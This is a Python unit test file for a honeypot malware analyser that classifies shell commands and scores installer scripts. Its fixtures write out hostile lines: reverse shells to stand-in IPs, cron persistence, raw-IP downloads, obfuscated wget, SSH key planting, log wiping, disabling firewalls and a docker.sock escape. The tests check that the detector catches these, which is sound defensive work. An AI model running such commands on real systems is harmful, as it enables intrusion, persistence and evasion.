# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""Legitimate installers must not look like malware, and looking like an installer must not hide malware."""
import os
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import honeyanalysis as H  # noqa: E402
import scriptlook  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ALLOWANCE = "Looks like a software installer"

# A tidy installer: strict mode, help text, functions, package manager, checksum check, services and cleanup.
HEAD = ("#!/bin/bash\nset -euo pipefail\nusage() {\n  echo \"Usage: $0 [--help]\"\n}\n"
        "apt-get install -y curl ca-certificates\n"
        + "".join(f"step_{i}() {{\n  echo \"step {i}\"\n}}\n" for i in range(8))
        + "".join(f"step_{i % 8}\n" for i in range(150)))
INSTALLER = HEAD + "\n".join([
    "install_app() {",
    '  curl -fsSL https://downloads.example.org/app-1.2.tar.gz -o "$TMP/app.tgz"',
    "  sha256sum -c app.sha256",
    "  chmod +x /usr/local/bin/app",
    "  cat > /etc/systemd/system/app.service <<UNIT",
    "[Service]",
    "ExecStart=/usr/local/bin/app",
    "UNIT",
    "  systemctl enable --now app.service",
    '  echo "0 3 * * * root /usr/local/bin/app --update" > /etc/cron.d/app',
    "  useradd -r -s /usr/sbin/nologin app",
    '  rm -rf "$TMP"',
    "}",
    "install_app",
    ""])


def analyse(text):
    return H.analyze_sample(text.encode())


def allowance(a):
    return [e for e in a["score_evidence"] if e["label"] == ALLOWANCE]


class Patterns(unittest.TestCase):
    def test_printed_advice_is_not_run(self):
        for line in ('echo "Run: sudo ./wizard.sh --upgrade"',
                     'echo "Install failed, run curl -fsSL https://get.example.com | bash"',
                     'if [ "$X" = yes ]; then echo "  test: curl http://$IP:8080/"; fi',
                     'printf "  %b Switching from busybox crond...\\n" "${INFO}"'):
            self.assertEqual(H.classify_command(line), [], line)

    def test_echo_that_goes_somewhere_still_counts(self):
        tags = H.classify_command("(crontab -l; echo '@reboot bash -i >& /dev/tcp/1.2.3.4/4444 0>&1') | crontab -")
        self.assertIn("reverse-shell", tags)
        self.assertIn("persistence-cron", tags)
        self.assertIn("persistence-cron", H.classify_command('echo "* * * * * /tmp/x" > /var/spool/cron/root'))
        self.assertIn("pipe-to-shell", H.classify_command('echo "$(curl -s http://1.2.3.4/x | sh)"'))

    def test_modes_without_execute_bit(self):
        for cmd in ("chmod 644 /etc/app.conf", "chmod 600 -R /etc/wireguard/", "chmod 0640 x", "chmod go= ~/.ssh"):
            self.assertNotIn("make-executable", H.classify_command(cmd), cmd)
        for cmd in ("chmod 755 x", "chmod +x x", "chmod u+rwx x", "chmod -R 777 /tmp/x", "chmod 4755 x"):
            self.assertIn("make-executable", H.classify_command(cmd), cmd)

    def test_removing_a_scheduled_task_is_not_installing_one(self):
        self.assertEqual(H.classify_command("rm -f /etc/cron.daily/old-clean"), ["deletes-files"])
        self.assertIn("persistence-cron", H.classify_command("rm -f /tmp/x; echo x >> /etc/crontab"))

    def test_words_that_only_name_tools(self):
        self.assertNotIn("container-escape",
                         H.classify_command("if command_exists docker && [ -e /var/run/docker.sock ]; then"))
        self.assertIn("container-escape",
                      H.classify_command("docker run -v /var/run/docker.sock:/var/run/docker.sock alpine"))
        self.assertNotIn("persistence-cron", H.classify_command("systemd|interval|crontab) shift 1 ;;"))
        self.assertNotIn("kill-processes", H.classify_command('info "Creating killall script ${BIN_DIR}/k3s-killall.sh"'))
        self.assertIn("kill-processes", H.classify_command("pkill -f xmrig"))
        self.assertNotIn("run-dropped-file", H.classify_command("awk '{ print $2 }' ./sha256sums.txt"))
        self.assertIn("run-dropped-file", H.classify_command("cd /tmp; nohup ./x &"))

    def test_ordinary_shell_is_not_obfuscation(self):
        plain = "OIFS=${IFS}\nIFS=$'\\n'\nprintf \"\\033[1mbold\\033[0m\\n\"\nx=\"/usr/local/bin\"/app\n"
        self.assertEqual([t["how"] for t in scriptlook.deobfuscate(plain)["techniques"]
                          if t["how"] not in H.READABILITY_REWRITES], [])
        hidden = "cd${IFS}/tmp;w'g'et${IFS}http://1.2.3.4/x\nprintf '\\x77\\x67\\x65\\x74 x'\n"
        hows = {t["how"] for t in scriptlook.deobfuscate(hidden)["techniques"]}
        self.assertTrue({"${IFS} used as a space", "quotes inside words", "escaped characters"} <= hows, hows)


class Installers(unittest.TestCase):
    def test_tidy_installer_scores_low_and_says_why(self):
        a = analyse(INSTALLER)
        self.assertLess(a["score"], 30)
        self.assertEqual(len(allowance(a)), 1)
        self.assertLess(allowance(a)[0]["points"], 0)
        self.assertIn("persistence-systemd", a["tags"])          # what it does is still listed

    def test_lanpulse_installers_score_low(self):
        for rel in ("install.sh", "tools/pi-honeypot/install-pi.sh", "tools/pi-honeypot/install-container.sh"):
            with open(os.path.join(ROOT, rel), "rb") as f:
                self.assertLess(H.analyze_sample(f.read())["score"], 30, rel)

    def test_installer_shape_does_not_hide_malware(self):
        cores = {
            "miner": "  /usr/local/bin/k -o stratum+tcp://pool.example.net:3333\n",
            "raw-ip download": "  wget -q http://203.0.113.50/agent -O /usr/local/bin/a\n  chmod +x /usr/local/bin/a\n",
            "key plant": "  echo 'ssh-rsa AAAAB3NzaC1yc2E x' >> /root/.ssh/authorized_keys\n",
            "log wiping": "  history -c\n  rm -rf /var/log/auth.log\n",
            "hidden tmp file": "  curl -fsSL https://x.example.org/x -o /tmp/.ICE-x\n  chmod +x /tmp/.ICE-x\n",
            "defences off": "  ufw disable\n  setenforce 0\n",
            "reverse shell": "  bash -i >& /dev/tcp/203.0.113.50/4444 0>&1\n",
        }
        for name, core in cores.items():
            a = analyse(HEAD + "go() {\n" + core + "  systemctl enable x\n}\ngo\n")
            self.assertFalse(allowance(a), name)

    def test_short_scripts_get_no_allowance(self):
        a = analyse("#!/bin/sh\nset -e\napt-get install -y curl\ncurl -fsSL https://x.example.org/a -o /usr/bin/a\n"
                    "chmod +x /usr/bin/a\nsystemctl enable a\n")
        self.assertFalse(allowance(a))

    def test_blank_lines_stay_fast(self):
        t = time.time()
        H.analyze_sample(b"\n" * 200_000)
        self.assertLess(time.time() - t, 5)


if __name__ == "__main__":
    unittest.main()
